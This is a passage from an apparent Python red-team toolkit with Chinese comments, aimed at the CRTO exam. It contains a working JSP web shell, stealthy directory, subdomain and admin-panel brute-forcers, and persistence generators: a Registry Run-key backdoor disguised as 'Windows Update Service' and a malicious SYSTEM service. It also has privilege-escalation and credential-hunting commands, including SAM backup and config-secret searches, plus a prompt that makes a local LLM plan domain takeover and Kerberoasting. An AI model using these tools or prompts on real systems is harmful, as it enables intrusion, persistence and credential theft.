            'jsp': '<%@ page import="java.io.*" %><% if (request.getParameter("cmd") != null) { Process p = Runtime.getRuntime().exec(request.getParameter("cmd")); DataInputStream dis = new DataInputStream(p.getInputStream()); String line = null; while ((line = dis.readLine()) != null) { out.println(line); } } %>'
        }
        
        shell_code = shells.get(shell_type)
        if not shell_code:
            raise ValueError(f"不支援的 Web Shell 類型: {shell_type}")

        filename = f"shell.{shell_type}"
        self.console.print(f"[green]✅ Web Shell 生成成功。建議檔名: {filename}[/green]")
        return {'shell_code': shell_code, 'filename': filename}

class PoCManager:
    """
    Proof of Concept (PoC) 管理器 v1.0
    負責註冊、管理和查找 PoC 腳本。
    """
    def __init__(self, pocs_dir: str = "pocs"):
        self.console = Console()
        self.pocs_path = Path(pocs_dir)
        self.registry_file = self.pocs_path / "registry.json"
        self._ensure_registry_exists()

    def _ensure_registry_exists(self):
        """確保 PoC 目錄和註冊文件存在。"""
        try:
            self.pocs_path.mkdir(exist_ok=True)
            if not self.registry_file.exists():
                self.registry_file.write_text(json.dumps({}))
        except OSError as e:
            self.console.print(f"[bold red]❌ 無法創建 PoC 目錄或註冊文件: {e}[/bold red]")
            raise

    def _read_registry(self) -> Dict[str, Any]:
        """讀取註冊文件內容。"""
        try:
            return json.loads(self.registry_file.read_text())
        except (json.JSONDecodeError, FileNotFoundError) as e:
            self.console.print(f"[bold red]❌ 讀取 PoC 註冊文件失敗: {e}[/bold red]")
            return {}

    def _write_registry(self, data: Dict[str, Any]):
        """將數據寫入註冊文件。"""
        try:
            self.registry_file.write_text(json.dumps(data, indent=2))
            return True
        except OSError as e:
            self.console.print(f"[bold red]❌ 寫入 PoC 註冊文件失敗: {e}[/bold red]")
            return False

    def register_poc(self, name: str, script_path: str, description: str = "") -> bool:
        """
        註冊一個新的 PoC 腳本。

        :param name: PoC 的簡短名稱
        :param script_path: PoC 腳本的相對路徑
        :param description: PoC 的簡短描述
        :return: 註冊成功返回 True，否則返回 False
        """
        script_file = Path(script_path)
        if not script_file.exists():
            self.console.print(f"[bold red]❌ 錯誤: 腳本文件不存在於 '{script_path}'[/bold red]")
            return False

        registry = self._read_registry()
        if name in registry:
            self.console.print(f"[yellow]⚠️  警告: 名為 '{name}' 的 PoC 已存在。將會覆蓋。[/yellow]")
        
        registry[name] = {
            "path": script_path,
            "description": description,
            "registered_at": datetime.now().isoformat()
        }

        if self._write_registry(registry):
            self.console.print(f"[green]✅ PoC '{name}' 已成功註冊。[/green]")
            return True
        return False

    def list_pocs(self) -> Dict[str, Any]:
        """列出所有已註冊的 PoC。"""
        return self._read_registry()

    def get_poc_path(self, name: str) -> Optional[str]:
        """
        根據名稱獲取 PoC 腳本的路徑。

        :param name: PoC 的名稱
        :return: 腳本路徑字串，如果未找到則返回 None
        """
        registry = self._read_registry()
        poc = registry.get(name)
        if poc:
            return poc.get("path")
        self.console.print(f"[bold red]❌ 錯誤: 未找到名為 '{name}' 的 PoC。[/bold red]")
        return None

class WebAnalyzer:
    """Web應用分析器 v2.0"""

    def __init__(self):
        """初始化分析器"""
        self.console = Console()
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:107.0) Gecko/20100101 Firefox/107.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15",
        ]

    def _get_session(self, random_user_agent: bool = False) -> requests.Session:
        """根據需要創建一個帶有特定 User-Agent 的 requests session。"""
        try:
            import requests
        except ImportError:
            raise EnvironmentError("Requests 模組未安裝。請執行 `pip install requests`。")
            
        session = requests.Session()
        user_agent = random.choice(self.user_agents) if random_user_agent else self.user_agents[0]
        session.headers.update({'User-Agent': user_agent})
        return session

    def bruteforce_directories(self, base_url: str, **kwargs) -> List[Dict[str, Any]]:
        """
        對指定的 URL 執行目錄爆破。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 5)

        # 在真實場景中，應使用文件加載
        common_dirs = [
            'admin', 'backup', 'conf', 'db', 'files', 'images', 'includes', 'js', 'css',
            'logs', 'temp', 'tmp', 'upload', 'uploads', 'vendor', 'api', 'rest', 'graphql',
            'swagger', 'docs', '.git', '.svn', 'config', 'phpmyadmin', 'test', 'dev'
        ]
        
        found_dirs = []
        self.console.print(f"\n[bold yellow]🔍 開始對 {base_url} 進行目錄爆破...[/bold yellow]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_dir(dir_path: str):
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))

                session = self._get_session(random_user_agent)
                url = f"{base_url.rstrip('/')}/{dir_path}"
                response = session.get(url, timeout=timeout_s, allow_redirects=False)
                if response.status_code in [200, 301, 302, 403]:
                    result = {
                        'url': url,
                        'status': response.status_code,
                        'size': len(response.content)
                    }
                    self.console.print(f"[green]✅ 發現: {result['url']} (狀態: {result['status']}, 大小: {result['size']} B)[/green]")
                    return result
            except requests.RequestException:
                pass
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_dir = {executor.submit(check_dir, directory): directory for directory in common_dirs}
            for future in concurrent.futures.as_completed(future_to_dir):
                result = future.result()
                if result:
                    found_dirs.append(result)
                    
        self.console.print(f"[bold green]⏹️  目錄爆破完成。發現 {len(found_dirs)} 個有效路徑。[/bold green]")
        return found_dirs

    def enumerate_subdomains(self, domain: str, **kwargs) -> List[Dict[str, Any]]:
        """
        對指定域名執行子網域列舉。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 3)
        
        # 在真實場景中，應使用文件加載
        common_subdomains = [
            'www', 'mail', 'ftp', 'admin', 'blog', 'dev', 'test', 'staging', 'api', 'cdn',
            'static', 'img', 'images', 'media', 'support', 'docs', 'wiki', 'forum', 'vpn', 'portal'
        ]
        
        found_subdomains = []
        self.console.print(f"\n[bold cyan]🔍 開始對 {domain} 進行子網域列舉...[/bold cyan]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_subdomain(sub: str):
            full_domain = f"{sub}.{domain}"
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))

                # 簡單的 DNS 解析檢查
                socket.gethostbyname(full_domain)
                
                # 嘗試 HTTP 連接以獲取標題
                try:
                    session = self._get_session(random_user_agent)
                    response = session.get(f"http://{full_domain}", timeout=timeout_s)
                    title = self._extract_title(response.text)
                except requests.RequestException:
                    title = "無法連接"

                result = {'subdomain': full_domain, 'title': title}
                self.console.print(f"[green]✅ 發現: {result['subdomain']} (標題: {result['title']})[/green]")
                return result

            except socket.gaierror:
                pass # 解析失敗，子網域不存在
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_sub = {executor.submit(check_subdomain, sub): sub for sub in common_subdomains}
            for future in concurrent.futures.as_completed(future_to_sub):
                result = future.result()
                if result:
                    found_subdomains.append(result)

        self.console.print(f"[bold green]⏹️  子網域列舉完成。發現 {len(found_subdomains)} 個子網域。[/bold green]")
        return found_subdomains

    def _extract_title(self, html_content: str) -> str:
        """從 HTML 內容中提取標題"""
        if not BeautifulSoup:
            return 'N/A (bs4 未安裝)'
        try:
            soup = BeautifulSoup(html_content, 'html.parser')
            title = soup.find('title')
            return title.text.strip() if title else '無標題'
        except Exception:
            return '無法解析標題'
            
    def find_admin_panels(self, base_url: str, **kwargs) -> List[Dict[str, Any]]:
        """
        掃描常見的管理後臺路徑。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 5)

        # 在真實場景中，應使用更全面的文件
        admin_paths = [
            'admin', 'administrator', 'admin.php', 'admin.asp', 'admin.jsp',
            'wp-admin', 'phpmyadmin', 'pma', 'cpanel', 'webadmin', 'login'
        ]
        
        found_panels = []
        self.console.print(f"\n[bold magenta]🔍 開始對 {base_url} 進行後臺路徑掃描...[/bold magenta]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_path(path: str):
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))
                
                session = self._get_session(random_user_agent)
                url = urljoin(base_url, path)
                response = session.get(url, timeout=timeout_s, allow_redirects=False)
                # 成功訪問 (200) 或重定向 (301, 302) 通常都意味著路徑存在
                if response.status_code in [200, 301, 302]:
                    result = {
                        'url': url,
                        'status': response.status_code,
                        'title': self._extract_title(response.text)
                    }
                    self.console.print(f"[green]✅ 發現潛在後臺: {url} (狀態: {result['status']})[/green]")
                    return result
            except requests.RequestException:
                pass
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_path = {executor.submit(check_path, path): path for path in admin_paths}
            for future in concurrent.futures.as_completed(future_to_path):
                result = future.result()
                if result:
                    found_panels.append(result)
                    
        self.console.print(f"[bold green]⏹️  後臺路徑掃描完成。發現 {len(found_panels)} 個潛在後臺。[/bold green]")
        return found_panels

    def extract_sensitive_info(self, url: str) -> Dict[str, List[str]]:
        """
        從單個 URL 的響應內容中提取敏感信息。

        :param url: 目標 URL
        :return: 包含各類敏感信息的字典
        """
        self.console.print(f"\n[bold yellow]🔍 開始從 {url} 提取敏感資訊...[/bold yellow]")
        info = {
            'emails': [],
            'phones': [],
            'comments': [],
            'potential_keys': []
        }
        try:
            session = self._get_session() # 這裡可以使用預設 User-Agent
            response = session.get(url, timeout=10)
            if response.status_code != 200:
                self.console.print(f"[yellow]⚠️ 無法訪問 {url} (狀態碼: {response.status_code})[/yellow]")
                return info

            content = response.text
            
            # 提取電子郵件
            info['emails'] = list(set(re.findall(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', content)))
            
            # 提取電話號碼 (簡單正則)
            info['phones'] = list(set(re.findall(r'(\d{3}[-\.\s]??\d{3}[-\.\s]??\d{4}|\(\d{3}\)\s*\d{3}[-\.\s]??\d{4}|\d{10,11})', content)))

            # 提取 HTML/JS 註釋
            info['comments'] = re.findall(r'(<!--.*?-->|//.*?$|/\*.*?\*/)', content, re.DOTALL | re.MULTILINE)

            # 提取看起來像 API Key 或密碼的東西 (高熵長字串)
            info['potential_keys'] = list(set(re.findall(r'[a-zA-Z0-9/+]{20,}', content)))

            self.console.print(f"[green]✅ 資訊提取完成。[/green]")
            
        except requests.RequestException as e:
            self.console.print(f"[red]❌ 提取資訊時發生錯誤: {e}[/red]")
        
        return info

    def detect_web_shells(self, base_url: str, **kwargs) -> List[Dict[str, Any]]:
        """
        掃描並檢測目標網站上是否存在已知的 Web Shell。
        """
        # 隱匿參數
        rate_limit = kwargs.get('rate_limit', 20)
        jitter_ms = kwargs.get('jitter_ms', 0)
        random_user_agent = kwargs.get('random_user_agent', False)
        timeout_s = kwargs.get('timeout_s', 5)

        # 在真實場景中，應使用更全面的文件
        shell_paths = [
            'shell.php', 'cmd.php', 'backdoor.php', 'r57.php', 'c99.php',
            'b374k.php', 'webshell.php', 'shell.asp', 'cmd.asp', 'shell.jsp'
        ]
        
        # 簡單但有效的 Web Shell 內容特徵
        shell_signatures = [
            'system(', 'exec(', 'shell_exec(', 'passthru(', 'eval(', 'base64_decode('
        ]

        found_shells = []
        self.console.print(f"\n[bold red]🔍 開始對 {base_url} 進行 Web Shell 掃描...[/bold red]")
        self.console.print(f"[dim]   (速率: {rate_limit} req/s, 抖動: {jitter_ms}ms, 超時: {timeout_s}s)[/dim]")

        def check_shell(path: str):
            try:
                # 應用速率限制與抖動
                time.sleep(1.0 / rate_limit)
                if jitter_ms > 0:
                    time.sleep(random.uniform(0, jitter_ms / 1000.0))

                session = self._get_session(random_user_agent)
                url = urljoin(base_url, path)
                response = session.get(url, timeout=timeout_s)
                if response.status_code == 200:
                    content = response.text.lower()
                    for signature in shell_signatures:
                        if signature in content:
                            result = {
                                'url': url,
                                'signature_found': signature,
                                'status': response.status_code
                            }
                            self.console.print(f"[red]🚨 發現潛在 Web Shell: {url} (特徵: {signature})[/red]")
                            return result
            except requests.RequestException:
                pass
            return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=rate_limit) as executor:
            future_to_path = {executor.submit(check_shell, path): path for path in shell_paths}
            for future in concurrent.futures.as_completed(future_to_path):
                result = future.result()
                if result:
                    found_shells.append(result)
                    
        self.console.print(f"[bold green]⏹️  Web Shell 掃描完成。發現 {len(found_shells)} 個潛在目標。[/bold green]")
        return found_shells

    def analyze_target(self, url):
        """分析Web目標的基礎信息 (例如 Headers)"""
        results = []
        
        try:
            import requests
            
            console.print(f"[blue]🔍 分析Web應用: {url}[/blue]")
            
            # 基本HTTP請求
            response = requests.get(url, timeout=10)
            
            # 分析響應頭
            headers_analysis = self._analyze_headers(response.headers)
            results.extend(headers_analysis)
            
            # 分析響應內容
            content_analysis = self._analyze_content(response.text)
            results.extend(content_analysis)
            
        except Exception as e:
            console.print(f"[red]❌ Web分析錯誤: {str(e)}[/red]")
        
        return results
    
    def _analyze_headers(self, headers):
        """分析HTTP頭"""
        findings = []
        
        # 檢查安全頭
        security_headers = {
            'X-Frame-Options': 'Clickjacking protection missing',
            'X-Content-Type-Options': 'MIME type sniffing protection missing',
            'X-XSS-Protection': 'XSS protection missing',
            'Strict-Transport-Security': 'HSTS missing',
            'Content-Security-Policy': 'CSP missing'
        }
        
        for header, description in security_headers.items():
            if header not in headers:
                findings.append({
                    'finding': description,
                    'risk_level': 'Medium',
                    'category': 'Security Headers',
                    'timestamp': datetime.now().isoformat()
                })
        
        # 檢查服務器信息洩露
        if 'Server' in headers:
            findings.append({
                'finding': f'Server information disclosed: {headers["Server"]}',
                'risk_level': 'Low',
                'category': 'Information Disclosure',
                'timestamp': datetime.now().isoformat()
            })
        
        return findings
    
    def _analyze_content(self, content):
        """分析頁面內容"""
        findings = []
        
        # 檢查常見漏洞模式
        if 'sql' in content.lower() and 'error' in content.lower():
            findings.append({
                'finding': 'Possible SQL error message detected',
                'risk_level': 'High',
                'category': 'SQL Injection',
                'timestamp': datetime.now().isoformat()
            })
        
        if '<script>' in content.lower():
            findings.append({
                'finding': 'Inline JavaScript detected',
                'risk_level': 'Low',
                'category': 'Code Analysis',
                'timestamp': datetime.now().isoformat()
            })
        
        return findings

class CredentialManager:
    """憑證管理器"""
    
    def __init__(self):
        self.credentials = {}
    
    def add_credential(self, target, username, password, service):
        """添加憑證"""
        if target not in self.credentials:
            self.credentials[target] = []
        
        self.credentials[target].append({
            'username': username,
            'password': password,
            'service': service,
            'timestamp': datetime.now().isoformat()
        })

class EvidenceCollector:
    """證據收集器"""
    
    def __init__(self):
        self.evidence_dir = "evidence"
        if not os.path.exists(self.evidence_dir):
            os.makedirs(self.evidence_dir)
    
    def collect_screenshot(self, description):
        """收集截圖"""
        # 實際實現需要pillow或其他截圖庫
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        filename = f"screenshot_{timestamp}.png"
        
        console.print(f"[blue]📸 截圖保存: {filename}[/blue]")
        return filename
    
    def collect_file(self, source_path, description):
        """收集文件"""
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        filename = f"evidence_{timestamp}_{os.path.basename(source_path)}"
        
        # 複製文件到證據目錄
        console.print(f"[blue]📁 文件收集: {filename}[/blue]")
        return filename

class ReportGenerator:
    """報告生成器"""
    
    def generate_html_report(self, data):
        """生成HTML報告"""
        html_template = """
        <!DOCTYPE html>
        <html>
        <head>
            <title>CRTO紅隊測試報告</title>
            <meta charset="UTF-8">
            <style>
                body { font-family: Arial, sans-serif; margin: 20px; }
                .header { background: #2c3e50; color: white; padding: 20px; }
                .summary { background: #ecf0f1; padding: 15px; margin: 20px 0; }
                .finding { margin: 10px 0; padding: 10px; border-left: 4px solid #3498db; }
                .high { border-color: #e74c3c; }
                .medium { border-color: #f39c12; }
                .low { border-color: #27ae60; }
            </style>
        </head>
        <body>
            <div class="header">
                <h1>🎯 CRTO紅隊測試報告</h1>
                <p>生成時間: {timestamp}</p>
            </div>
            <div class="summary">
                <h2>測試摘要</h2>
                <p>總發現: {total_findings}</p>
                <p>測試目標: {targets_tested}</p>
                <p>測試時長: {duration}</p>
            </div>
            <div class="findings">
                <h2>發現詳情</h2>
                {findings_html}
            </div>
        </body>
        </html>
        """
        
        # 實際實現會填入真實數據
        return html_template

class PersistenceManager:
    """
    v1.0: 提供在目標系統上建立持久化後門的方法。
    """
    def __init__(self):
        """初始化持久化管理器。"""
        self.console = Console()

    def add_registry_run_key(self, key_name: str, command: str) -> str:
        """
        生成一個 PowerShell 指令，該指令會在 HKEY_CURRENT_USER 的 Run 鍵中新增一個條目以實現持久化。

        Args:
            key_name: 要在登錄檔中建立的鍵名 (例如 "Windows Update Service")。
            command: 當使用者登入時要執行的完整命令字串。

        Returns:
            一個可以直接在目標 PowerShell 中執行的命令字串。
        """
        # 對雙引號進行轉義，以確保命令可以被正確地包含在 PowerShell 的字串中
        escaped_command = command.replace('"', '`"')
        
        ps_command = f'Set-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name "{key_name}" -Value "{escaped_command}"'
        
        self.console.print(f"[bold green]✅ 已生成登錄檔持久化指令。[/bold green]")
        self.console.print(f"   [dim]鍵名:[/dim] {key_name}")
        self.console.print(f"   [dim]命令:[/dim] {command}")
        self.console.print(f"   [dim]執行此 PowerShell 指令會將後門添加到目前使用者的 Run Key 中。[/dim]")
        return ps_command

    def get_create_service_cmd(self, service_name: str, display_name: str, bin_path: str) -> str:
        """
        生成用於建立惡意服務的 `sc.exe` 指令。

        Args:
            service_name: 服務的內部名稱 (例如, "SysCoreSvc")。
            display_name: 在服務管理器中顯示的名稱 (例如, "System Core Service")。
            bin_path: 指向惡意執行檔的完整路徑。

        Returns:
            完整的 sc.exe create 指令。
        """
        command = (
            f'sc.exe create "{service_name}" displayName= "{display_name}" binPath= "{bin_path}" '
            'start= "auto" obj= "LocalSystem"'
        )
        self.console.print(f"[bold cyan]🔩 已生成惡意服務建立指令[/bold cyan]")
        self.console.print(f"   [dim]此指令會建立一個名為 '{display_name}' 的服務，它會以 SYSTEM 權限自動啟動。[/dim]")
        return command

class AISuggestionEngine:
    """
    v1.0: 根據掃描結果提供戰術建議。
    """
    def __init__(self, ollama_host: str = "http://localhost:11434", model_name: str = "mistral"):
        """初始化 AI 建議引擎。"""
        self.console = Console()
        self.ollama_host = ollama_host
        self.model_name = model_name
        self.client = ollama.Client(host=self.ollama_host)
        self.console.print(f"[bold blue]✨ AISuggestionEngine 已使用 Ollama 進行初始化。[/bold blue]")
        self.console.print(f"   [dim]Ollama 主機:[/dim] {self.ollama_host}")
        self.console.print(f"   [dim]模型名稱:[/dim] {self.model_name}")

    def generate_suggestions(self, scan_results: Dict[str, Any], current_target_state: Dict[str, Any] = None) -> List[str]:
        """
        根據 Nmap 掃描結果和當前目標狀態，使用本地 LLM 生成攻擊建議。

        Args:
            scan_results: 來自 NetworkScanner._parse_nmap_xml 的結構化字典。
            current_target_state: (可選) 包含當前攻擊狀態的字典，例如已獲取的憑證、權限等。

        Returns:
            一個包含建議字串的列表。
        """
        self.console.print("\n[bold magenta]🧠 正在請求 AI 生成攻擊建議...[/bold magenta]")

        # 構建 LLM 的輸入提示
        prompt_parts = [
            "你是一個經驗豐富的紅隊滲透測試專家，你的任務是分析提供的掃描結果和目標的最新攻擊狀態。"
            "你的首要目標是幫助使用者完成 CRTO 考試目標，包括："
            "1. 獲取域管理員權限 (如果尚未達成)。"
            "2. 控制至少 2 臺主機 (如果尚未達成)。"
            "3. 提取至少 1 個旗標 (例如關鍵設定檔中的敏感資訊)。"
            "基於當前進度，請生成下一步的最佳攻擊建議，並考慮以下優先級："
            "- 如果權限較低，優先考慮權限提升或憑證存取。"
            "- 如果有憑證，優先考慮橫向移動或 Kerberoasting。"
            "- 持續進行內部偵察以發現更多攻擊面。"
            "只返回一個包含 JSON 格式的建議列表，每個建議都應包含 'action' 和 'parameters' 鍵。"
            "'action' 應該是可執行的命令，例如 'recon list-users' 或 'privesc check-unquoted-paths'。"
            "'parameters' 是一個字典，包含命令所需的所有參數。"
            "**範例輸出格式**："
            "```json\n["
            "    {\"action\": \"privesc check-unquoted-paths\", \"parameters\": {}},"
            "    {\"action\": \"lateral wmic-exec\", \"parameters\": {\"target_ip\": \"192.168.1.100\", \"username\": \"admin\", \"password\": \"Password123!\", \"command_to_execute\": \"whoami\"}},"
            "    {\"action\": \"kerberos roast\", \"parameters\": {\"dc_ip\": \"192.168.1.1\", \"domain\": \"corp.local\", \"username\": \"svc_account\", \"password\": \"Password123!\", \"output_file\": \"krb_hashes.txt\"}}"
            "]\n```"
            "在提供 JSON 輸出之前，請先用一兩句話簡要解釋為什麼提出這些建議。"
            "以下是掃描結果和當前目標狀態 (如果提供):\n"
        ]
        prompt_parts.append("### 掃描結果:\n" + json.dumps(scan_results, indent=2))
        if current_target_state:
            prompt_parts.append("### 當前目標狀態:\n" + json.dumps(current_target_state, indent=2))
        
        # 嘗試向 Ollama 服務器發送請求
        try:
            # Ollama API 調用
            response = self.client.generate(
                model=self.model_name,
                prompt="".join(prompt_parts),
                format="json", # 要求 LLM 返回 JSON 格式
                options={
                    "temperature": 0.7, # 調整創造性
                    "num_ctx": 4096 # 上下文長度
                }
            )
            
            # 從響應中提取文本並解析 JSON
            raw_output = response['response']
            # 尋找 JSON 塊的開始和結束
            json_start = raw_output.find('[')
            json_end = raw_output.rfind(']')
            
            if json_start != -1 and json_end != -1:
                json_string = raw_output[json_start : json_end + 1]
                suggestions_data = json.loads(json_string)
                
                # 將 JSON 數據轉換為字符串列表，以便與現有框架兼容
                formatted_suggestions = []
                for s in suggestions_data:
                    action = s.get('action', '未知操作')
                    params = ", ".join(f"{k}='{v}'" for k, v in s.get('parameters', {}).items())
                    formatted_suggestions.append(f"{action} {params}")
                
                return formatted_suggestions
            else:
                self.console.print("[bold red]❌ Ollama 返回的內容不是有效的 JSON 格式。[/bold red]")
                self.console.print(f"[dim]原始輸出:[/dim] {raw_output}")
                return ["AI 建議解析失敗: 無法從 LLM 響應中提取 JSON。"]

        except requests.exceptions.ConnectionError as e:
            self.console.print(f"[bold red]❌ 無法連接到 Ollama 服務器 ({self.ollama_host}): {e}[/bold red]")
            self.console.print("[yellow]請確認 Ollama 服務正在運行，並且模型已下載。[/yellow]")
            return ["AI 建議失敗: 無法連接到本地 LLM。"]
        except json.JSONDecodeError as e:
            self.console.print(f"[bold red]❌ 解析 Ollama 響應的 JSON 失敗: {e}[/bold red]")
            self.console.print(f"[dim]原始響應:[/dim] {raw_output}")
            return ["AI 建議解析失敗: LLM 返回了無效的 JSON。"]
        except Exception as e:
            self.console.print(f"[bold red]❌ 從 Ollama 獲取建議時發生未知錯誤: {e}[/bold red]")
            return ["AI 建議失敗: 未知錯誤。"]

class PrivilegeEscalationChecker:
    """
    v1.0: 提供檢查目標系統上常見權限提升向量的方法。
    """
    def __init__(self):
        """初始化權限提升檢查器。"""
        self.console = Console()

    def get_unquoted_service_paths_cmd(self) -> str:
        """
        生成用於查找未加引號服務路徑的 WMIC 指令。
        這是一個常見的權限提升向量。
        """
        command = (
            'wmic service get name,displayname,pathname,startmode '
            '| findstr /i "auto" | findstr /i /v "c:\\windows\\\\" '
            '| findstr /i /v """'
        )
        self.console.print("[bold cyan]🩺 已生成「未引用的服務路徑」檢查指令[/bold cyan]")
        self.console.print("   [dim]此指令會尋找所有自動啟動、路徑包含空格且未被引號包圍的服務。[/dim]")
        self.console.print("   [yellow]注意:[/yellow] [dim]找到後，您需要手動檢查是否對路徑中的某個目錄有寫入權限。[/dim]")
        return command

    def get_sensitive_files_search_cmd(self, drive: str = "C:\\") -> str:
        """
        生成一個 PowerShell 指令，用於在指定磁碟中搜尋包含敏感關鍵字的常見設定檔。

        Args:
            drive: 要搜尋的磁碟機代號 (例如 "C:\\")。

        Returns:
            一個可以直接在目標 PowerShell 中執行的命令字串。
        """
        # 常見的敏感檔案名
        filenames = [
            "unattended.xml", "unattend.xml", "sysprep.xml", "sysprep.inf",
            "web.config", "appsettings.json", "localsettings.json"
        ]
        
        # 要在檔案內容中搜尋的關鍵字
        keywords = "password", "passwd", "pwd", "credential", "apikey", "secret"
        
        powershell_script_template = r"""
$filenames = @({filenames_ps});
$keywords = @({keywords_ps});
Get-ChildItem -Path "{drive_path}" -Include $filenames -Recurse -ErrorAction SilentlyContinue | `
Select-String -Pattern $keywords | `
Select-Object Path, LineNumber, Line | `
Format-Table -AutoSize -Wrap
"""
        filenames_ps = ", ".join([f"'{name}'" for name in filenames])
        keywords_ps = ", ".join([f"'{kw}'" for kw in keywords])
        drive_path_formatted = drive.replace('\\', '/')

        powershell_script = powershell_script_template.format(
             filenames_ps=filenames_ps,
            keywords_ps=keywords_ps,
            drive_path=drive_path_formatted
        )
        powershell_script_oneliner = powershell_script.replace('\n', '; ').replace('`', '``') # 確保 ` 符號被轉義
        ps_command = f"powershell.exe -NoProfile -ExecutionPolicy Bypass -Command \"{powershell_script_oneliner}\""
        self.console.print(f"[bold green]✅ 已生成敏感檔案搜尋指令。[/bold green]")
        self.console.print(f"   [dim]搜尋目標:[/dim] {drive} 下的 {len(filenames)} 種類型檔案")
        self.console.print(f"   [dim]搜尋關鍵字:[/dim] {', '.join(keywords)}")

        return ps_command

    def get_always_install_elevated_cmd(self) -> str:
        """
        生成兩個 reg query 指令，用於檢查 'AlwaysInstallElevated' 註冊表項是否被啟用。

        Returns:
            一個包含兩個指令的字串，可以直接在目標 cmd 中執行。
        """
        # 如果 HKEY_CURRENT_USER 和 HKEY_LOCAL_MACHINE 中的這兩個鍵值都存在且為 1，
        # 則表示存在提權漏洞。
        cmd1 = 'reg query HKCU\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated'
        cmd2 = 'reg query HKLM\\Software\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated'
        
        full_cmd = f"{cmd1} && {cmd2}"
        
        self.console.print(f"[bold green]✅ 已生成 'AlwaysInstallElevated' 檢查指令。[/bold green]")
        self.console.print(f"   [dim]說明: 如果兩個指令的輸出結果中，REG_DWORD 的值都為 0x1，則漏洞存在。[/dim]")
        
        return full_cmd

    def get_writable_services_check_cmd(self) -> str:
        """
        生成一個 PowerShell 指令，用於查找當前用戶擁有寫入權限的服務。

        Returns:
            一個可以直接在目標 PowerShell 中執行的命令字串。
        """
        ps_command = r"""
$services = Get-WmiObject -Class Win32_Service | Select-Object Name, PathName
$vulnerable_services = @()

foreach ($service in $services) {
    $path = $service.PathName
    if ($path -and $path -notlike '"*"' -and $path -notlike "'*'") {
        $path = $path.Split(' ')[0]
    } else {
        $path = $path -replace '"','' -replace "'",''
    }

    if (Test-Path -Path $path) {
        $acl = Get-Acl -Path $path
        foreach ($access in $acl.Access) {
            # 檢查當前用戶或用戶所屬的組是否有寫入權限
            if (
                $access.FileSystemRights -match "Write|Modify|FullControl" -and
                $access.AccessControlType -eq "Allow" -and
                ($access.IdentityReference -eq $env:USERNAME -or 
                 (New-Object System.Security.Principal.NTAccount($access.IdentityReference)).Translate([System.Security.Principal.SecurityIdentifier]).IsWellKnown('S-1-5-32-545') -or # Users group
                 (New-Object System.Security.Principal.NTAccount($access.IdentityReference)).Translate([System.Security.Principal.SecurityIdentifier]).IsWellKnown('S-1-1-0')) # Everyone
            ) {
                $vulnerable_services += [PSCustomObject]@{
                    Name = $service.Name
                    Path = $path
                    Identity = $access.IdentityReference
                    Rights = $access.FileSystemRights
                }
                break # 找到一個漏洞就足夠了
            }
        }
    }
}

if ($vulnerable_services) {
    Write-Host "[+] 發現潛在的可寫服務漏洞:" -ForegroundColor Green
    $vulnerable_services | Format-Table -AutoSize
} else {
    Write-Host "[-] 未發現明顯的可寫服務漏洞。" -ForegroundColor Yellow
}
"""
        self.console.print(f"[bold green]✅ 已生成 '可寫服務' 檢查指令。[/bold green]")
        return ps_command.strip()

    def get_sam_system_backup_search_cmd(self) -> str:
        """
        生成一個 cmd 指令，用於在系統中搜尋 SAM 和 SYSTEM 登錄檔的備份。

        Returns:
            一個可以直接在目標 cmd 中執行的命令字串。
        """
        # 這個指令會在整個 C 槽搜尋名為 SAM 和 SYSTEM 的檔案，
        # /s 表示遞迴搜尋子目錄，/b 表示使用純格式 (只顯示路徑)。
        # 我們將結果重定向到一個臨時檔案，然後再讀取和刪除它，以避免權限問題。
        # 最後，過濾掉預設的、受保護的登錄檔路徑。
        cmd = (
            'dir C:\\SAM /s /b 2>nul & '
